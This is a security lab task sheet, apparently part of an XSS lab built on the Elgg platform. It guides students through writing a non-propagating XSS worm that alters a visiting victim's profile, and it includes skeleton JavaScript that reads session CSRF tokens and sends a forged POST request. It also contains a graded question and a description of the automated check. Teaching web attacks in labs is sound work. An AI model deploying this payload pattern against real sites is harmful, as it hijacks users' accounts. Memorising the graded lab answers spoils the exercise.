The objective of this task is to modify the victim's profile when the victim visits Samy's page. Specifically, modify the victim's "About Me" field. We will write an XSS worm to complete the task. This worm does not self-propagate; in Task 6, we will make it self-propagating.

Similar to the previous task, we need to write a malicious JavaScript program that forges HTTP requests directly from the victim's browser, without the intervention of the attacker. To modify a profile, we should first find out how a legitimate user edits or modifies his/her profile in Elgg. More specifically, we need to figure out how the HTTP POST request is constructed to modify a user's profile. We will use Firefox's HTTP inspection tool. Once we understand what the modify-profile HTTP POST request looks like, we can write a JavaScript program to send out the same HTTP request. We provide a skeleton JavaScript code that aids in completing the task.

```html
<script type="text/javascript">
window.onload = function(){
  //JavaScript code to access user name, user guid, Time Stamp __elgg_ts
  //and Security Token __elgg_token
  var userName="&name="+elgg.session.user.name;
  var guid="&guid="+elgg.session.user.guid;
  var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
  var token="&__elgg_token="+elgg.security.token.__elgg_token;

  //Construct the content of your url.
  var content=...;     //FILL IN

  var samyGuid=...;    //FILL IN

  var sendurl=...;     //FILL IN

  if(elgg.session.user.guid!=samyGuid)           // ①
  {
     //Create and send Ajax request to modify profile
     var Ajax=null;
     Ajax=new XMLHttpRequest();
     Ajax.open("POST", sendurl, true);
     Ajax.setRequestHeader("Content-Type",
                           "application/x-www-form-urlencoded");
     Ajax.send(content);
  }
}
</script>
```

Similar to Task 4, the above code should be placed in the "About Me" field of Samy's profile page, and the Text mode should be enabled before entering the above JavaScript code.

> **Note:** As in Task 4, Firefox's HTTP inspection tool is the Network tool of its Developer Tools.

> **Questions:** Please answer the following questions:
>
> - **Question 3:** Why do we need Line ①? Remove this line, and repeat your attack. Report and explain your observation.

> **Check:** the Check empties Alice's profile (every field, her display name back to Alice, and no widgets or message board posts on her profile page), then logs in as Alice in a hidden tab of your Firefox and opens Samy's profile. It passes when her profile has changed afterwards, from that visit, and Samy's own profile has not changed. Do not use Elgg while it runs: if anyone else uses it meanwhile, the Check cannot tell what its visit did, and fails.
